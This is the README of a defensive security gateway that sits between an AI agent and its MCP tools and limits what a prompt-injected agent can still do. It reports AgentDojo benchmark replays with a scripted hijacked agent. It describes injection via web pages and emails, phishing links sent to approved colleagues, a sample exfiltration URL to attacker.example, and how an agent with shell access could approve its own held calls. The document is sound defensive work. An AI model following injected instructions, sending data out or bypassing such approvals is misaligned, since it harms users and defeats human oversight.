# Agent tool gateway

A security gateway between an AI agent and its tools. When an agent reads a web page or an email, hidden text in it can take over the agent (prompt injection). This gateway does not try to detect that. It assumes it has happened, and limits what the agent can still do.

It is a proxy for the Model Context Protocol (MCP), the common way to connect agents to tools. Python standard library only, and no AI model takes part in any decision.

## Result

Replayed on [AgentDojo](https://github.com/ethz-spylab/agentdojo) v1.2.2, a public benchmark from ETH Zurich, as a **fully hijacked agent** that carries out every attack it reads:

| | Attacks that succeeded | Normal tasks finished without asking a person | Approvals needed for all 97 tasks |
|---|---|---|---|
| No gateway | 605 of 605 | 97 of 97 | 0 |
| Gateway, nothing approved in advance | **0 of 605** | 37 of 97 | 94 |
| Gateway, with an address book | **21 of 605** | 48 of 97 | 68 |

Two things to take from this:

- **Safety costs approvals.** About half of the normal tasks or more need a person at least once. How much depends on the work: 14 of 20 travel tasks ran freely, but only 1 of 21 chat tasks did without an address book.
- **An approved recipient is not an approved message.** All 21 successes are the same attack: sending a phishing link to a colleague who is in the address book. The policy checks where a message goes and leaves its text free.

### What these numbers do and do not say

- No AI model was run. The benchmark's own scripted solutions were replayed, so "605 of 605" is the worst case by design and not how often a real model is fooled.
- The 0 depends on a person refusing the attack when asked. The gateway holds the call; it does not judge it. In the replay the person approves the user's own calls and nothing else. Real people get tired and click yes.
- 9 of the 35 attack goals have no scripted solution in the benchmark and were not tested (8 in the office suite, 1 in travel). 4 more pairs were left out because the scripted attack fails even without a gateway.
- One travel attack only asks the agent to *say* something false. No tool gateway can stop that.
- The policies come from this project, not from the benchmark. The rule for sorting tools is stated in `benchmark/run.py` and was set before the first run. After the first run the scoring changed, not the policy: at first, an attack counted as stopped if the user's own call was held before the agent read the malicious text. That hid 7 of the 21 successes.
- The benchmark calls the gateway's code directly. The path through real processes is covered by a test with the demo server.

Full figures: [docs/benchmark.json](docs/benchmark.json).

## How it decides

1. **Only listed tools.** A tool that is not in the policy is hidden and refused.
2. **Pinned descriptions.** A tool whose description or parameters changed since you reviewed it is hidden, because a description can carry an injection too.
3. **Taint.** Once a result from an untrusted source, or an error message, reaches the agent, the session is marked. The mark survives a restart and is shared by all gateways that use the same state folder.
4. **In a marked session, a call with an effect runs only if every argument is covered by the policy.** Otherwise it is held. A person can approve that exact call, once, within ten minutes.
5. **Everything is logged** with a hash of the arguments, not their content.

A web address counts as an effect: opening `https://attacker.example/?d=secret` sends the secret.

## Try it

```
cd demo
python ../gateway.py pin --policy policy.json --pins pins.json -- python server.py
python ../gateway.py run --policy policy.json --pins pins.json --state ../state -- python server.py
```

`run` is the command to put in an MCP client in place of the server's own. Held calls:

```
python gateway.py pending --state state
python gateway.py approve --state state <id>
python gateway.py reset --state state      (start of a new agent session)
```

A policy says for each tool whether it has an effect, whether its results can be trusted, and which argument values are fine:

```json
"send_email": {"effect": true, "returns": "trusted", "known": {"to": ["team@office.example"]}, "free": ["text"]}
```

## Tested

| | |
|---|---|
| 19 tests, including a scripted hijacked agent against the demo server in real processes | run on Windows |
| Removing 21 protections from the code one at a time | the tests noticed every one |
| AgentDojo replay | run twice, identical results |
| A real AI model, a real MCP client or a third-party MCP server | **not tested** |

## Limits

- **It only sees tools that go through it.** An agent that can run commands on the same computer could approve its own calls or edit the state folder. Run the agent without that access.
- `reset` is manual. Forgetting it means more approvals; running it in the middle of a session removes the protection.
- Local servers (stdio) and tools only. Prompts, resources and requests from the server to the model are refused.
- Results marked trusted in the policy are believed. A wrong mark opens a hole.

## Not a new idea

Docker, Microsoft and [taintmcp](https://github.com/khs28/taintmcp) offer gateways with similar protections, and tracking untrusted data is an old technique. What this project adds is a measurement that anyone can repeat, including what the protection costs.

## Repeat the benchmark

```
python -m venv .venv
.venv/Scripts/python -m pip install agentdojo==0.1.35      (.venv/bin/python on Linux and macOS)
.venv/Scripts/python benchmark/run.py
```
